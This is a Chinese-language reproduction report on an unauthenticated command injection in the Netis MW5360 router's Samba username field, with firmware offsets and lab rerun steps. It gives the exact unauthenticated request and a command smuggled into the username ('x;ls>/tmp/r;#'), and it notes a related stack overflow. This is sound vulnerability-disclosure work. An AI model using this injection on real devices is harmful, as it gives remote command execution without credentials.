# VULN-mw5360-82-cmdinj-samba-username —— Netis MW5360 V1.0.1.7563 未授权 smbUsername 命令注入（cscripts samba.sh createSambaAccount）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563
  （镜像 digest `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞：厂商 `/bin/script/*.sh` 全是指向 `/bin/script/cscripts`（MIPS32-LE ELF，173.2 KB）的
  符号链接。`samba.sh` 分支 `call_samba`（0x41de68）读取 MIB 的 `smbUsername`（oid 0x1ca，
  32 字节字符串）与 `smbPassword`（oid 0x1cb），然后调 `createSambaAccount`（0x41dd20）。
  该函数把用户名**不加引号**地拼进
  `RunSystemCmd("echo -ne '%s\n%s' | smbpasswd -a -s %s 2>/dev/null", password, password, username)`
  （0x41de48）。用户名中的 `;` 直接断句，后续由 RunSystemCmd 交给 `/bin/sh` 执行 ——
  **CWE-78**（OS Command Injection）。
- 入口：未认证 `POST /cgi-bin/skk_set.cgi`，表单
  `smb_set=1&smbEnabled=1&smbAccount=1&smbUsername=base64("x;ls>/tmp/r;#")`
  （`smbUsername` 是 type 0x10，表单提交 base64）。`skk_set` → `loop_set` 写 MIB oid 0x1ca；
  `smb_set` 动作随后调用 `/bin/script/samba.sh`（libapmib.so 的脚本名表中有
  `/bin/script/samba.sh`）。全程不带 Cookie，`skk_get.cgi?...app=routerState` 返回
  `"login_flag":"0"`。
- 证据：
  - `evidence/VULN-mw5360-82-cmdinj-samba-username.pcap` —— 82 帧，46880 字节，sha256
    `5dc84cd864c9beda1ae935f529ccd7dc47ea2b1f906433492b8de09e60518e9b`，
    本次运行 nonce `RV-91ded0aea297bfa559da30a9`（PCAP 原始字节中出现 4 次，HTTP 请求头
    `X-Repro-Nonce` 携带）
  - `poc/vuln-mw5360-82-cmdinj-samba-username.py` —— 独立可跑，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
- CVSS 3.1：`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8 (Critical)**
  （网络可达、无需认证、无需交互；命令以 cgi 进程身份在路由器上执行）

## 2. 前置条件与边界

- **无需认证**：PoC 从始至终不带 Cookie，`skk_get.cgi?...app=routerState` 返回
  `"login_flag":"0"`。`skk_set.cgi` 在默认 MIB 下的未授权可达性与 VULN-mw5360-11、34、36 一致。
- **字段**：`smbUsername` 是 32 字节字符串（mib_table：oid 0x1ca，type 0x10 base64，
  pMib+0x5dbf，size 0x20）。enabled/account 两个门开关（oid 0x1c8、0x1c9）需为 1，同一 POST
  一并写入即可（默认 MIB 下可写）。
- **载荷长度上限（重要）**：`createSambaAccount` 在拼 shell 命令之前先做
  `sprintf(buf, "%s::0:0:%s:/:/bin/sh", username, username)`（0x41dde0，buf=$fp+0x2c），
  输出长度 = 2×len(username)+16，而该栈缓冲区到保存的 `$ra`（$fp+0x54）只有 0x28 字节、
  到参数指针（$fp+0x58/$fp+0x5c）只有 0x2c 字节。用户名长于约 13 字节会先冲掉保存的
  `$ra`/参数指针，使命令在真正执行前崩溃（qemu-user 报 signal 11）。PoC 使用 13 字节载荷
  `x;ls>/tmp/r;#`（2×13+16=42 < 44），参数指针保持完好：注入的 `ls > /tmp/r` 先执行，
  随后函数返回时因 `$ra` 尾部被踩而崩溃（输出中可见 `qemu: uncaught target signal 11`）。
  这一栈溢出是同一函数里的独立内存安全问题，本报告只用它说明载荷上限，不把它算作本项证据。
- **lab 的 binfmt 限制（lab 特有，必须披露）**：本镜像容器里 vendor `samba.sh`（cscripts 的
  ELF，`e_ident[8]=1`）不能被 `/bin/sh` 直接 exec —— qemu-mipsel 的 binfmt_misc magic 要求
  `e_ident[8]=0`。PoC 因此直接执行同一个厂商脚本：

      docker exec <容器> /hostbin/busybox timeout 12 \
          /qemu-mipsel-static /bin/script/samba.sh

  容器通过 `docker ps --format '{{.Names}} {{.Ports}}'` 按端口反查得到；这是 lab 的
  观测/触发手段，不是攻击面的一部分。
- **影响边界**：命令以 netis.cgi（或 shell_exec 拉起的脚本）的进程身份运行；PoC 仅以
  `ls > /tmp/r` 作为可观测证据，没有做反弹/回传。

## 3. 复现环境

- 镜像：`docker images` 自发现 `netis-mw5360:1.0.1.7563`
  （镜像 digest `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 固件：Netis MW5360 V1.0.1.7563，`/bin/netis.cgi` sha256
  `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`；
  `/bin/script/samba.sh` → `cscripts`
- 容器启动：

      docker run -itdP --name mw5360_w7d <镜像>
      PORT=$(docker port mw5360_w7d 80/tcp | sed 's/.*://')

- 验证器：`repro-verify.sh`（dumpcap 在 `lo0` 上按 `--capture-port $PORT` 被动抓包）
- 依赖：python3 标准库；docker CLI（lab 内 `docker exec` 触发 `/qemu-mipsel-static`）

## 4. 可重跑步骤

    cd /Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563
    export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH
    docker rm -f mw5360_w7d >/dev/null 2>&1
    IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E 'netis-mw5360:1\.0\.1\.7563$' | head -1)
    docker run -itdP --name mw5360_w7d "$IMG"
    PORT=$(docker port mw5360_w7d 80/tcp | sed 's/.*://')
    REPRO_NONCE=RV-91ded0aea297bfa559da30a9 \
      python3 poc/vuln-mw5360-82-cmdinj-samba-username.py --target http://127.0.0.1:$PORT
    bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-82-cmdinj-samba-username.py \
      --target http://127.0.0.1:$PORT --cve VULN-mw5360-82-cmdinj-samba-username \
      --iface lo0 --capture-port $PORT --max-secs 60

## 5. 判定依据

- 静态：
  - `call_samba` 0x41de68：`apmib_get(0x1c8, smbEnabled)` 0x41dee0、
    `apmib_get(0x1c9, smbAccount)` 0x41def4、`apmib_get(0x1ca, username)` 0x41dff0、
    `apmib_get(0x1cb, password)` 0x41e004、`createSambaAccount` 调用点 0x41e01c。
  - `createSambaAccount` 0x41dd20：`sprintf(buf,
    "%s::0:0:%s:/:/bin/sh", username, username)` 0x41dde0；`RunSystemCmd` 0x41de48，
    格式串 0x4293d0 `echo -ne '%s\n%s' | smbpasswd -a -s %s 2>/dev/null`，参数顺序
    （0x10($sp) 密码、0x14($sp) 密码、0x18($sp) 用户名）由 0x41de18–0x41de28 的
    `sw *($fp+0x5c)`/`sw *($fp+0x58)` 确认。
  - MIB 描述表（libapmib.so）：oid 0x1ca `smbUsername`，type 0x10，偏移 0x5dbf，size 0x20。
  - libapmib.so 脚本名表含 `/bin/script/samba.sh`（由 skk_set 的 `smb_set` 动作触发）。
- 动态（本次运行 PCAP 绑定）：
  - 帧数 82，字节数 46880，sha256 `5dc84cd864c9beda1ae935f529ccd7dc47ea2b1f906433492b8de09e60518e9b`，
    nonce `RV-91ded0aea297bfa559da30a9` 在 PCAP 原始字节中出现 4 次。
  - `skk_set.cgi` 响应 `["SUCCESS"]`；`skk_get.cgi` 回显
    `"smbUsername":"eDtscz4vdG1wL3I7Iw=="`（= base64("x;ls>/tmp/r;#")，证明字段即 oid 0x1ca）。
  - 触发后容器内 `/tmp/r` 存在且内容为 `ls` 输出的目录列表（`bin`、`dev`、`etc`、`web` 等 124 字节）。
  - 触发前对照：良性用户名 `smbuser` 跑 samba.sh 后 `/tmp/r` 不存在；载荷写入但未跑
    samba.sh 时 `/tmp/r` 不存在。

## 6. 对照表

| 步骤 | 输入 | 观测 | 结论 |
|---|---|---|---|
| 未认证 | 无 Cookie GET routerState | HTTP 200 `"login_flag":"0"` | 免认证可达 |
| 对照 1（良性） | `smbUsername=base64("smbuser")` + 跑 samba.sh | `/tmp/r` 不存在 | 正常用户名无执行 |
| 对照 2（存而不触发） | `smbUsername=base64("x;ls>/tmp/r;#")`，不跑 samba.sh | `/tmp/r` 不存在 | 载荷未执行前无副作用 |
| 回读 | `skk_get.cgi` | `"smbUsername":"eDtscz4vdG1wL3I7Iw=="` | 字段绑定 oid 0x1ca |
| 触发 | 跑 `samba.sh`（qemu-mipsel-static） | `/tmp/r` 出现，内容为目录列表；随后进程 signal 11 | `;` 断句 + shell 执行（CWE-78 成立） |

## 7. 没测/边界

- 未在真机（非 qemu-user lab）上验证；lab 里 vendor 脚本由 qemu-mipsel-static 直接拉起
  （原因见 §2 的 binfmt 说明）。
- 载荷限定在 13 字节以避开 `createSambaAccount` 的栈溢出（见 §2）；因此没能用长载荷写
  任意长命令或上传内容。该栈溢出（`sprintf` 无边界检查，CWE-121）是另一条独立问题，
  本报告没有去构造控制流、也没有登记。
- 未验证 `smbPassword` 是否也被写入 MIB（skk_get 回显为空），本项不依赖它。
- 未验证真实设备上 `smb_set` 动作是否确实以 `{"/bin/script/samba.sh", NULL}` 形态调
  shell_exec（依赖 libapmib.so 的脚本名表 + skk_set 表项；lab 的 binfmt 限制使该链路无法
  直接观测）。

## 8. 参考

- 厂商固件 rootfs：`/bin/script/cscripts`（samba.sh → cscripts）
- libapmib.so：MIB 描述表（oid 0x1ca `smbUsername`）与脚本名表（`/bin/script/samba.sh`）
- 插件验证器：`repro-verify.sh`（严格 PASS + nonce 绑定）
